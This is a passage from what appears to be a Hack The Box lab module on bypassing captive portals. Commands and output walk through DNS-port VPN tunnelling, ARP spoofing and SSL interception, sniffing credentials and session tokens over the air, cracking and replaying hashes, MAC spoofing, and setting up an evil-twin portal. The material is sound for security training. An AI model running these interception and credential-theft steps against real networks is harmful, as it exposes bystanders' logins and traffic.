persist-key
persist-tun
remote-cert-tls server
auth SHA512
ignore-unknown-option block-outside-dns
verb 3
```


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> In the lab environment, a sample <b>.ovpn</b> file is already provided on the desktop.
</div>


Then subsequently attempt to connect to the OpenVPN server:


```shell
sudo openvpn htb.ovpn 

[sudo] password for wifi: 
2025-02-22 12:56:16 --cipher is not set. Previous OpenVPN version defaulted to BF-CBC as fallback when cipher negotiation failed in this case. If you need this fallback please add '--data-ciphers-fallback BF-CBC' to your configuration and/or add BF-CBC to --data-ciphers.
2025-02-22 12:56:16 OpenVPN 2.5.11 x86_64-pc-linux-gnu [SSL (OpenSSL)] [LZO] [LZ4] [EPOLL] [PKCS11] [MH/PKTINFO] [AEAD] built on Sep 17 2024
2025-02-22 12:56:16 library versions: OpenSSL 3.0.2 15 Mar 2022, LZO 2.10
2025-02-22 12:56:16 Outgoing Control Channel Encryption: Cipher 'AES-256-CTR' initialized with 256 bit key
2025-02-22 12:56:16 Outgoing Control Channel Encryption: Using 256 bit message hash 'SHA256' for HMAC authentication
2025-02-22 12:56:16 Incoming Control Channel Encryption: Cipher 'AES-256-CTR' initialized with 256 bit key
2025-02-22 12:56:16 Incoming Control Channel Encryption: Using 256 bit message hash 'SHA256' for HMAC authentication
2025-02-22 12:56:16 TCP/UDP: Preserving recently used remote address: [AF_INET]10.0.3.9:53
2025-02-22 12:56:16 Socket Buffers: R=[212992->212992] S=[212992->212992]
2025-02-22 12:56:16 UDP link local: (not bound)
2025-02-22 12:56:16 UDP link remote: [AF_INET]10.0.3.9:53
2025-02-22 12:56:16 TLS: Initial packet from [AF_INET]10.0.3.9:53, sid=8f483348 9be27f2f
2025-02-22 12:56:16 VERIFY OK: depth=1, CN=Easy-RSA CA
2025-02-22 12:56:16 VERIFY KU OK
2025-02-22 12:56:16 Validating certificate extended key usage
2025-02-22 12:56:16 ++ Certificate has EKU (str) TLS Web Server Authentication, expects TLS Web Server Authentication
2025-02-22 12:56:16 VERIFY EKU OK
2025-02-22 12:56:16 VERIFY OK: depth=0, CN=server
2025-02-22 12:56:16 Control Channel: TLSv1.3, cipher TLSv1.3 TLS_AES_256_GCM_SHA384, peer certificate: 2048 bit RSA, signature: RSA-SHA256
2025-02-22 12:56:16 [server] Peer Connection Initiated with [AF_INET]10.0.3.9:53
2025-02-22 12:56:16 PUSH: Received control message: 'PUSH_REPLY,redirect-gateway def1 bypass-dhcp,dhcp-option DNS 192.168.2.1,dhcp-option DNS 10.0.3.1,block-outside-dns,route-gateway 10.8.0.1,topology subnet,ping 10,ping-restart 120,ifconfig 10.8.0.2 255.255.255.0,peer-id 0,cipher AES-256-GCM'
2025-02-22 12:56:16 Unrecognized option or missing or extra parameter(s) in [PUSH-OPTIONS]:4: block-outside-dns (2.5.11)
2025-02-22 12:56:16 OPTIONS IMPORT: timers and/or timeouts modified
2025-02-22 12:56:16 OPTIONS IMPORT: --ifconfig/up options modified
2025-02-22 12:56:16 OPTIONS IMPORT: route options modified
2025-02-22 12:56:16 OPTIONS IMPORT: route-related options modified
2025-02-22 12:56:16 OPTIONS IMPORT: --ip-win32 and/or --dhcp-option options modified
2025-02-22 12:56:16 OPTIONS IMPORT: peer-id set
2025-02-22 12:56:16 OPTIONS IMPORT: adjusting link_mtu to 1624
2025-02-22 12:56:16 OPTIONS IMPORT: data channel crypto options modified
2025-02-22 12:56:16 Data Channel: using negotiated cipher 'AES-256-GCM'
2025-02-22 12:56:16 Outgoing Data Channel: Cipher 'AES-256-GCM' initialized with 256 bit key
2025-02-22 12:56:16 Incoming Data Channel: Cipher 'AES-256-GCM' initialized with 256 bit key
2025-02-22 12:56:16 net_route_v4_best_gw query: dst 0.0.0.0
2025-02-22 12:56:16 net_route_v4_best_gw result: via 10.0.3.1 dev eth0
2025-02-22 12:56:16 ROUTE_GATEWAY 10.0.3.1/255.255.255.0 IFACE=eth0 HWADDR=da:a3:de:06:a7:90
2025-02-22 12:56:16 TUN/TAP device tun0 opened
2025-02-22 12:56:16 net_iface_mtu_set: mtu 1500 for tun0
2025-02-22 12:56:16 net_iface_up: set tun0 up
2025-02-22 12:56:16 net_addr_v4_add: 10.8.0.2/24 dev tun0
2025-02-22 12:56:16 net_route_v4_add: 10.0.3.9/32 via 10.0.3.1 dev eth0 table 0 metric -1
2025-02-22 12:56:16 net_route_v4_add: 0.0.0.0/1 via 10.8.0.1 dev [NULL] table 0 metric -1
2025-02-22 12:56:16 net_route_v4_add: 128.0.0.0/1 via 10.8.0.1 dev [NULL] table 0 metric -1
2025-02-22 12:56:16 Initialization Sequence Completed
```

If the connection is successful, we should be able to access the public internet, effectively bypassing the captive portal. This method works because the network allows outbound UDP traffic on port 53 for DNS queries, and our VPN tunnel leverages this open port to establish a secure connection, circumventing the portal’s restrictions.

![Message: Internet Access Granted. Successfully bypassed the captive portal. Button: Go to Homepage.](images/module-299-016.png)

![Google homepage with search bar, buttons for Google Search and I'm Feeling Lucky, and sign-in option.](images/module-299-015.png)


---

### Pitfalls of this Technique

There are a few pitfalls that may relegate this to be a poor technique for us when attempting to bypass a captive portal.

1. If there is a local DNS server, chances are Port 53/UDP is in use, and possibly monitored by the captive portal system.
2. We cannot do much within the network at this point, due to our connection being virtually routed outside of the LAN.

All in all, this technique can work in some cases where we simply need an internet connection, but it will not provide us much strategic advantage when attempting to compromise the rest of the network.


# ARP Spoofing and Hijacking

---

ARP (Address Resolution Protocol) Spoofing is a technique used in Man-in-the-Middle (MiTM) attacks where an attacker sends falsified ARP messages on a local network. This allows the attacker to associate their MAC address with the IP address of another device, such as the gateway or a target machine. When the attack works, all traffic intended for the target is rerouted through the attacker's machine, enabling them to intercept, modify, or block communications.

![Diagram of ARP Spoofing: Internet connects to Network Access Point, which connects to Attacker, then to Victim.](images/module-299-018.png)


---

## How ARP Spoofing Works:

- `Scanning the Network`: The attacker identifies active hosts and the gateway IP.
- `Poisoning ARP Cache`: The attacker sends spoofed ARP replies, tricking devices into associating the attacker’s MAC address with the gateway IP.
- `Intercepting Traffic`: Since victims unknowingly send their packets to the attacker, the attacker can eavesdrop, modify, or inject malicious payloads.
- `Relaying Traffic`: To avoid detection, the attacker forwards the traffic to the actual gateway, maintaining normal connectivity for the victim.

![Diagram comparing normal network with ARP spoof attack: Left shows direct router to system connection. Right shows attacker intercepting, posing as router and system.](images/module-299-017.png)

Once an attacker successfully performs an ARP spoofing attack, they gain a Man-in-the-Middle (MITM) position between the gateway and the client. This allows them to execute various MITM attacks, including:

- `Traffic Interception (Sniffing)`: Capturing unencrypted data exchanged between the client and the network.
- `DNS Spoofing`: Redirecting the client to a malicious website by providing fake DNS responses.
- `SSL Downgrade Attacks`: Forcing the client to use weaker encryption protocols, making traffic easier to decrypt.
- `SSL Interception`: Using tools like Ettercap to intercept HTTPS connections, allowing credentials and sensitive data to be captured.

By leveraging these techniques, an attacker can manipulate network traffic, steal credentials, inject malicious content, or redirect users to phishing sites.

---

### Using Arpspoof

After connecting to the `HTB-Guest` WiFi network using the wlan0 interface, we can run the `ifconfig wlan0` command to view the assigned IP address and the MAC address of the interface.

```shell
ifconfig wlan0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 200.200.200.62  netmask 255.255.255.0  broadcast 200.200.200.255
        inet6 fe80::9d20:8a4a:a68e:a9bd  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 2374  bytes 467896 (467.8 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 7438  bytes 817312 (817.3 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

From the output above, the assigned IP address is `200.200.200.62`, and the MAC address of the interface is `02:00:00:00:01:00`.

Next, we can use nmap to scan the network and identify all active clients.


```shell
sudo nmap -v -n -sn  200.200.200.0/24  | awk '/is up/ {print up}; {gsub (/\(|\)/,""); up = $NF}'

200.200.200.1
200.200.200.58
200.200.200.59
200.200.200.60
200.200.200.62
```


Let's assume our target client has the IP address `200.200.200.60`. Before performing an ARP spoofing attack, if we log in to the client device and run `arp -a`, we would see the following output, showing that the MAC address for the gateway `200.200.200.1` is `52:cd:8c:79:ad:87`.

```shell
arp -a

captive.htb.local (200.200.200.1) at 52:cd:8c:79:ad:87 [ether] on wlan0
? (192.168.2.1) at <incomplete> on wlan0
```

We can now use arpspoof to perform an ARP spoofing attack:

`arpspoof -i wlan0 -t <clientIP> <gatewayIP>`

`arpspoof -i wlan0 -t <gatewayIP> <clientIP>`


The first command tricks the client into thinking the attacker's MAC address belongs to the gateway, while the second command deceives the gateway into believing the attacker's MAC address belongs to the client, establishing a Man-in-the-Middle (MITM) position.


```shell
sudo arpspoof -i wlan0 -t 200.200.200.60 200.200.200.1

2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
2:0:0:0:1:0 2:0:0:0:3:0 0806 42: arp reply 200.200.200.1 is-at 2:0:0:0:1:0
```


```shell
arpspoof -i wlan0 -t 200.200.200.1 200.200.200.60

2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
2:0:0:0:1:0 52:cd:8c:79:ad:87 0806 42: arp reply 200.200.200.60 is-at 2:0:0:0:1:0
```

After executing the attack, if we log in to the client device and run `arp -a` again, we will see that the gateway `200.200.200.1` now has the MAC address `02:00:00:00:01:00`, which belongs to our (attacker's) wlan0 interface.


```shell
arp -a

captive.htb.local (200.200.200.1) at 02:00:00:00:01:00 [ether] on wlan0
? (192.168.2.1) at <incomplete> on wlan0
```

This confirms that we have successfully achieved a Man-in-the-Middle (MITM) position. Now, all traffic from the client device will be routed through our attacker VM, allowing various attacks such as sniffing, SSL interception, DNS spoofing, and SSL stripping.


---


### Using Ettercap

We can also use Ettercap to execute an ARP spoofing attack along with an HTTPS security bypass, positioning ourselves as a Man-in-the-Middle (MITM) between the client and the gateway. Ettercap offers three methods to bypass HTTPS security:

1. `SSL Interception`: The client must accept a self-signed or untrusted certificate.
2. `SSL Stripping`: The sslstrip plugin downgrades HTTPS connections to HTTP, removing the encryption.
3. `DNS Spoofing and Redirection`: Redirects the client to a web server controlled by the attacker. However, similar to SSL interception, the client must accept the self-signed or untrusted certificate for this method to work.

We will use ettercap to intercept SSL connections. The tool can be launched with its graphical user interface (GUI) for simplicity. Below is an example screenshot of opening Ettercap's UI.

![Desktop menu open, highlighting Internet > Ettercap, with options for Google Chrome and Wireshark.](images/module-299-029.png)



Once Ettercap is launched, select the `wlan0` interface, which is used to connect to the `HTB-Guest` Wi-Fi network. Then, click on the `checkmark` icon at the top to proceed.

![Ettercap interface showing setup options: Sniffing at startup toggle, Primary Interface set to wlan0, and Bridged sniffing option.](images/module-299-028.png)


After selecting the interface, click on the `Scan for Hosts` button at the top. This will scan the network for available hosts, specifically the clients also connected to the `HTB-Guest` Wi-Fi network.

![Ettercap interface with spider logo, showing status: 57 ports monitored, 28230 MAC vendor fingerprints, 1766 TCP OS fingerprints, 2182 known services. Starting Unified sniffing.](images/module-299-027.png)


When the scan is complete, click on the `Hosts List` option to view the available hosts. Here, we can see three client devices connected to the Wi-Fi network, excluding the gateway (200.200.200.1).

![Ettercap interface with spider logo, status: 2182 known services, starting Unified sniffing, scanning 255 hosts, 4 hosts added to list.](images/module-299-026.png)
![Ettercap host list showing IP addresses and MAC addresses, with options to delete host or add to target.](images/module-299-025.png)

Now, to intercept SSL connections, we ensure that the `HTTPS` service is added. To verify this, we click on `SSL Intercept` and confirm that the `HTTPS` service is listed for IPv4. This is usually enabled by default.

![Ettercap host list with IP and MAC addresses, menu open showing options like ARP poisoning and SSL Intercept highlighted.](images/module-299-024.png)
![Ettercap SSL Intercept tab showing IP versions, server IPs, and services. IPv4 HTTPS highlighted. Options to insert or remove redirect.](images/module-299-023.png)

Next, from the `Hosts List`, we add the gateway (`200.200.200.1`) as `Target 1` and leave `Target 2` empty. This ensures that all clients are automatically selected as `Target 2`, allowing us to replace their gateway’s MAC address with the attacker's MAC address of `wlan0` interface.

![Ettercap host list showing IP and MAC addresses. IP 200.200.200.1 highlighted. 'Add to Target 1' button selected.](images/module-299-022.png)

Finally, we initiate `ARP Poisoning` or `ARP Spoofing` attack. 

![Ettercap SSL Intercept tab showing IP versions and services. IPv4 HTTPS highlighted. Menu open with ARP poisoning option selected.](images/module-299-021.png)
![Ettercap ARP Poisoning dialog with options: Sniff remote connections checked, Only poison one-way unchecked. Cancel and OK buttons.](images/module-299-020.png)

With SSL interception having been enabled, clients visiting an SSL-secured website will be prompted to accept a self-signed certificate generated by Ettercap. If the client accepts the certificate and enters their credentials, those credentials will be captured in the Ettercap logs. The effectiveness of this technique hinges on the client’s willingness to accept the self-signed certificate when accessing the site.

![Ettercap SSL Intercept tab showing IP versions and services. ARP poisoning victims listed with IP and MAC addresses. HTTP request details with redacted user and password information.](images/module-299-019.png)

---

### Common Pitfalls with ARPSpoofing and SSLStripping

- If the network in question has preventative controls in place to prevent ARP Spoofing. We might want to look at the upcoming section to sniff/intercept this information externally.
- If the clients are not logging back in. This might be due to the client's browser. Many modern client browsers enforce https and don't accept self signed certificates, and as such these downgrades and interception might not work.
- If we are sandboxed by a network profile. Sometimes we might be sandboxed and unable to discover network clients internally. In this case, we might want to opt for an evil-twin hostile portal style attack instead, as we can attack the wireless medium easier than the network itself.

In the following section we will cover an approach similar to this one in which we will intercept these HTTP requests from the outside through the usage of `airodump-ng`.


# External HTTP Credential Interception

---

Many captive portals use HTTP for authentication, often combined with an open network. When the network is not using Enhanced Open, it may be possible to intercept credentials from outside the network.

---

### Differences in Authentication Mechanisms

Captive portals transmitting login credentials over HTTP can expose them to interception. Monitoring GET and POST requests allows us to capture usernames and passwords—sometimes in plaintext, other times hashed. Captured credentials may enable session hijacking.

In an attempt to mitigate this, many systems implement client-side hashing or obfuscation. If HTTPS is used, we might capture requests but not the form data. In those cases, internal SSL stripping or traffic interception techniques are more effective.

---

### Analyzing the Network in Question

To begin sniffing traffic externally, we need to enable monitor mode on our wireless interface. We can first check available interfaces with the following command:

```shell
iwconfig

wlan0     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short  long limit:2   RTS thr:off   Fragment thr:off
          Power Management:off
```


We can then put our wireless interface into monitor mode with the airmon-ng utility.

```shell
sudo airmon-ng start wlan0

PHY	Interface	Driver		Chipset

phy0	wlan0		rt2800usb	Ralink Technology, Corp. RT2870/RT3070
		(mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
		(mac80211 station mode vif disabled for [phy0]wlan0)
```


With the interface now in monitor mode, we can use airodump-ng to scan for available Wi-Fi networks and gather information about nearby access points.

```shell
sudo airodump-ng wlan0mon

CH  1 ][ Elapsed: 0 s ][ 1234-56-78 12:34 

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
00:9A:F2:4B:0F:91  -64   1       27        9    2   1   54   WPA2 CCMP   MGT  FakeNet
6A:48:AC:B4:EF:06  -42   1       27        9    2   1   54   OPN              HTB-Guest
```

---

### Capturing Plaintext Credentials

Once we've identified the target network for sniffing, we initiate a new scan to capture the traffic. By running airodump-ng with the `-w credcap` flag, we save the captured traffic to an output file.


```shell
sudo airodump-ng -c 1 --bssid 6A:48:AC:B4:EF:06 wlan0mon -w credcap

CH  1 ][ Elapsed: 30 s ][ 1234-56-78 12:34 

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

6A:48:AC:B4:EF:06  -18   0      239      130   11   1   54   OPN              HTB-Guest     

BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

6A:48:AC:B4:EF:06  6F:81:E0:9B:45:26  -54   54 - 6e    25      820
6A:48:AC:B4:EF:06  4D:EA:F7:C0:31:8D  -15   54 - 6e    25      820
6A:48:AC:B4:EF:06  3B:2C:55:04:29:9E  -64   54 - 6e    25      820
6A:48:AC:B4:EF:06  C6:7A:8F:ED:19:7C  -48   54 - 6e    25      820
6A:48:AC:B4:EF:06  86:ED:DC:FE:99:53  -53   54 - 6e    25      820
```

While this is running, in a second terminal we can open our capture in `Wireshark`.

```shell
sudo -E wireshark credcap-01.cap
```

We can utilize one of two filters in wireshark to make our efforts much easier. Ultimately, we are looking for HTTP POST and GET requests. In this case, we set the filter to `ip.dst == 192.168.0.1`, which targets the gateway hosting the captive portal.


`(http.request.method == "POST") or (http.request.method == "GET")`

`(http.request.method == "POST" && ip.dst == 192.168.0.1) or (http.request.method == "GET" && ip.dst == 192.168.0.1)`

![Network packet capture showing HTTP POST request from 192.168.0.239 to 192.168.0.1. Form data includes username 'admin' and password 'Password123$'.](images/module-299-032.png)

These filters eliminate unnecessary traffic from already authenticated devices, allowing us to capture credentials during the login process. If a user submits their credentials via a login form, we may intercept their authentication details.

Although this technique does not directly bypass the captive portal, it enables us to gain access beyond it by stealing valid authentication credentials. Once captured, we can use these credentials to log in to the captive portal and access the network.

![Login screen for Hack The Box, prompts for username and password to access HTB-Guest.](images/module-299-031.png)

---

### Capturing Hashed Credentials

During traffic analysis, we may capture a POST or GET request containing credentials. While the username may appear in plaintext, the password could be unreadable due to client-side hashing or obfuscation.

![HTML form data showing username 'admin', password as a hash, and submit action 'Sign In'.](images/module-299-030.png)

To better understand how these credentials are processed, we first need to connect to the network and analyze the client-side code responsible for hashing.

```shell
curl -v http://captive.htb.local

<snip>
<script>
	function submitPassword() {
        const passwordInput = document.getElementById("password");
        const passwordValue = passwordInput.value;
        
        // Base64 encode the password
        const base64EncodedPassword = btoa(passwordValue);
        
        // Hash the base64-encoded password using SHA-1
        const sha1Hash = sha1(base64EncodedPassword);
</script>
</snip>
```

The example above shows that the password is first Base64-encoded, then hashed using SHA-1. Notably, no salt is used. If salt is introduced, it could be either static or randomly generated.

#### Statically Generated

```javascript
function submitPassword() {
  const passwordInput = document.getElementById("password");
  const passwordValue = passwordInput.value;
  
  // Pre-generated salt
  const salt = "mysalt";
  
  // Concatenate salt and password
  const saltedPassword = salt + passwordValue;
  
  // Base64 encode the salted password
  const base64EncodedPassword = btoa(saltedPassword);
  
  // Hash the base64-encoded password using SHA-1
  const sha1Hash = sha1(base64EncodedPassword);
```

#### Randomly Generated

```javascript
function submitPassword() {
  const passwordInput = document.getElementById("password");
  const passwordValue = passwordInput.value;
  
  // Generate a random salt
  const saltBytes = new Uint8Array(16);
  crypto.getRandomValues(saltBytes);
  const salt = Array.from(saltBytes, byte => String.fromCharCode(byte)).join('');
  
  // Concatenate salt and password
  const saltedPassword = salt + passwordValue;
  
  // Base64 encode the salted password
  const base64EncodedPassword = btoa(saltedPassword);
  
  // Hash the base64-encoded password using SHA-1
  const sha1Hash = sha1(base64EncodedPassword);
```

This could be an indication of additional controls, meaning that each iteration of the authentication is specific to one device. While this might make it harder for us to connect to the captive portal without knowledge of the real password, it isn't impossible.

Suppose we want to retrieve the real password, we have two primary options:

1. `Crack the hash` – If the credentials are hashed, we can attempt to recover the plaintext password through hash cracking.
2. `Employ a hostile portal attack` – We can set up a rogue access point to trick users into entering their credentials directly (Covered in later section).

If the client does not use a salt, we can attempt to crack the hash with Hashcat using the following command where mode `100` is for SHA1 without salt.

```shell
hashcat -m 100 -a 0 12A00057AE853A05601D5FAFB7BC8141C37EAABE /path/to/wordlist
```

Conversely, if the hash includes a static salt, we can specify the salt using mode `110` in Hashcat:

```shell
hashcat -m 110 -a 0 4B866B26E76F822DED3C1ECE4B1772F25531286B:HTB-Salt /path/to/wordlist
```

---

#### Using a Hashed Password

First, let's examine how an intercepted unsalted hash can be used to authenticate with a captive portal. Just as before, we must first connect to the target wireless network. Once connected, we can use the `curl` utility to send a custom POST request to the captive portal server.

```shell
curl -X POST -d 'username=admin&password=391aa8b7234d908027efe09114f5453a&submit=Sign+In' 192.168.0.1

<html>
	<head>
		<...snip...?
	</head>
	<body>
		Thank for you for signing in Admin. You are now free to surf the network.
	</body>
</html>
```

Here, we use the hashed password instead of entering a plaintext password into the login form. Since the portal performs hashing client-side before sending the request, submitting the precomputed hash directly allows us to bypass this process.


#### Using a Salted and Hashed Password

If the captive portal applies static or random salting, concatenation, or other obfuscation techniques, direct hash submission may fail. These additional security measures often include session keys, cookies, or device-specific authentication tokens. We can test this by attempting to log in using the same approach as before:

```shell
curl -X POST -d 'username=admin&password=391aa8b7234d908027efe09114f5453a&submit=Sign+In' 192.168.0.1

<html>
	<head>
		<...snip...?
	</head>
	<body>
		Sorry, only one device per session. Please re-enter your username and password.
		<a>go back</a>
	</body>
</html>
```

In this case, we notice that these hashes truly are stored per-session. This too, however, is not impossible to bypass, and we might be able to take some additional steps towards success. We could potentially attempt to impersonate the device through MAC/IP spoofing as we did in the previous section.

Once we have identified the IP and MAC address of the target client (e.g., IP: 192.168.0.16, MAC: aa:bb:cc:dd:ee:ff), the next step is to spoof our MAC address to match the target. This can be done using the macchanger utility.

```shell
sudo ifconfig wlan0 down
sudo macchanger -m aa:bb:cc:dd:ee:ff wlan0
sudo ifconfig wlan0 up
```

Then, we would reconnect to the target network in question. At this point, we could add our static IP address assignment.


```shell
sudo ifconfig wlan0 192.168.1.16 netmask 255.255.255.0
sudo route add default via 192.168.0.1
```

Finally, we can test to see if we have bypassed the captive portal.


```shell
ping -c 4 8.8.4.4
```

All in all, this technique is really no different than simple MAC/IP spoofing, and is more effective than interception in most cases.

In the next section, we will explore the interception of session keys and cookies, and explore how they can be used to impersonate an authenticated user in a captive portal system.


# External HTTP Session Interception

---

Just like intercepting credentials in transit, it's also possible to capture session tokens or cookies used to maintain active user sessions. Captive portals often use these tokens to keep users authenticated, preventing the need to log in every time they reconnect to the network. These values are typically stored in the user's browser as cookies and expire after a set period.

In some cases, session cookies may have long expiration times, allowing us to reuse them as a method of bypassing authentication. This approach assumes there are no additional security mechanisms in place that would prevent session reuse.

---

### Sniffing the Network

As we did in the previous section, our first step is to identify and sniff a target access point on the public network. We can achieve this by using airodump-ng with the `-w sessioncap` argument to capture and save all output to a file for further analysis using Wireshark.


```shell
sudo airodump-ng -c 1 --bssid 6A:48:AC:B4:EF:06 wlan0mon -w sessioncap

CH  1 ][ Elapsed: 30 s ][ 1234-56-78 12:34 

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

6A:48:AC:B4:EF:06  -18   0      239      130   11   1   54   OPN              HTB-Guest     

BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

6A:48:AC:B4:EF:06  6F:81:E0:9B:45:26  -54   54 - 6e    25      820
6A:48:AC:B4:EF:06  4D:EA:F7:C0:31:8D  -15   54 - 6e    25      820
6A:48:AC:B4:EF:06  3B:2C:55:04:29:9E  -64   54 - 6e    25      820
6A:48:AC:B4:EF:06  C6:7A:8F:ED:19:7C  -48   54 - 6e    25      820
6A:48:AC:B4:EF:06  86:ED:DC:FE:99:53  -53   54 - 6e    25      820
```

While this is running , we can open Wireshark in another terminal and specify our filter once again.

```shell
sudo -E wireshark sessioncap-01.cap
```

`(http.request.method == "POST" && ip.dst == 192.168.0.1) or (http.request.method == "GET" && ip.dst == 192.168.0.1)`


![HTML form data showing session ID as a hash and submit action 'Sign In'.](images/module-299-033.png)



In this scenario, we might notice a session key being transmitted. This value allows a client to bypass the authentication process instead of signing in again. This mechanism is commonly seen on public websites, and many attachment-based phishing attacks target browser caches and credential vaults to retrieve such session keys.

For captive portals, the session key often represents the client device. We may encounter these in captive portals that do not rely solely on MAC address-based authentication, as MAC addresses are susceptible to spoofing. Instead, some captive portals use session-based authentication alone or in combination with MAC-based authentication for added security.

Similarly, after reconnecting to the public network, we can attempt to impersonate the already authenticated user, just as we did when leveraging stolen credentials.

```shell
curl -X POST -d "session=564awd54aaw65d456aw6aw54d44awd654a56wd4d654aw654d56awd654aw5864" http://192.168.0.1 -v

* Connected to 192.168.0.1 (192.168.0.1) port 80 (#0)
> POST / HTTP/1.1
> Host: 192.168.0.1
> User-Agent: curl/7.81.0
> Accept: */*
> Content-Length: 70
> Content-Type: application/x-www-form-urlencoded
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Date: Sat, 22 Mar 2025 21:47:33 GMT
< Server: Apache/2.4.52 (Ubuntu)
< Set-Cookie: PHPSESSID=ih2n9b62pktc1vfjh7s9u0ulqv; path=/
< Expires: Thu, 19 Nov 1981 08:52:00 GMT
< Cache-Control: no-store, no-cache, must-revalidate
< Pragma: no-cache
< Vary: Accept-Encoding
< Content-Length: 870
< Content-Type: text/html; charset=UTF-8
< 
```

Next, we use the obtained `PHPSESSID` along with the retrieved `session` token to access dashboard.php.

```shell
curl -X GET http://192.168.0.1/dashboard.php -b "session=564awd54aaw65d456aw6aw54d44awd654a56wd4d654aw654d56awd654aw5864; PHPSESSID=lbip8ricjd80h7ta0d08m49t3v" -L -v
```

We also have the ability to use the session token directly, inserting it as a cookie through the browser’s Developer Tools.


![Browser developer tools showing application tab with cookies for captive.htb.local. PHPSESSID and session values displayed. Message: No valid session or credentials.](images/module-299-034.png)

After performing a hard refresh of the captive portal page (using `Ctrl+Shift+R`), we would be logged in and able to capture the flag.


![Message: Access Granted. Button: Go to Homepage.](images/module-299-035.png)

Another approach is to exploit the captive portal through cross-site scripting (XSS). By leveraging XSS, we may be able to extract a user's session cookie when they connect to the network. We will explore this technique in more detail in a later section.

In the next section, we will discuss Hostile Portal Attacks. If we are restricted by a network profile and unable to discover internal network clients, we may need to adopt a different strategy. In such cases, an evil-twin hostile portal attack can be more effective, as it targets the wireless medium rather than the network itself.


# Hostile Portal Attacks

---

If our goal is to capture a user's username and password for the captive portal, we can employ a hostile portal attack using a rogue AP or evil-twin setup. This approach allows us to prompt users to enter their credentials on our fake captive portal, enabling us to capture and reuse them.

To begin, we launch a rogue access point (evil twin) configured with the same open authentication and BSSID as the target network. We then carry out a deauthentication attack to disconnect clients from the legitimate AP, coercing them to automatically connect to our rogue AP instead.

![Diagram of Evil Twin attack: Victim connects to Evil Twin network instead of Legitimate Network, allowing Attacker to intercept Internet browsing.](images/module-299-037.png)

Once connected, we host a fake captive portal that mimics the target AP’s login page, tricking users into entering their credentials, which we then capture.

![Diagram of network attack: Monitor/Deauth (wlan0) and FakeAP (wlan1) connect to Attacker, leading to Captive Portal, Cred Storage, Web Server, and Validation Script.](images/module-299-036.png)

---

#### General steps for Hostile Portal Attack:

1. Installing and Configuring Apache2 and PHP
2. Creating our Captive Portal
3. Configure the Routing
4. Setting up our Access Point
5. Denying Service
6. Harvest and Validate Credentials

---


### 1. Installing and Configuring Apache2 and PHP

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Apache2</b> and <b>PHP</b> are pre-installed within the lab environment, allowing us to focus directly on executing the attack. The following setup steps are provided solely for demonstration purposes.
</div>

One of the easiest ways to impersonate a legitimate captive portal is by setting up our own. To make it as convincing as possible, we will install, configure, and set up Apache2 and PHP to host a cloned version of the target captive portal.

First, we need to install and configure Apache2, PHP, and enable the Apache2 rewrite engine.

```shell
sudo apt-get install apache2 php libapache2-mod-php
```

To enable the Apache re-write engine, we run following command.

```shell
sudo a2enmod rewrite
```

Next, we need to allow overrides in the `/` and `/var/www` directories. To do this, we edit the `/etc/apache2/apache2.conf` file as shown below.

```config
<Directory />
	Options FollowSymLinks
	AllowOverride All
	Require all denied
</Directory>
<Directory /var/www/>
	Options Indexes FollowSymLinks
	AllowOverride All
	Require all granted
</Directory>
```


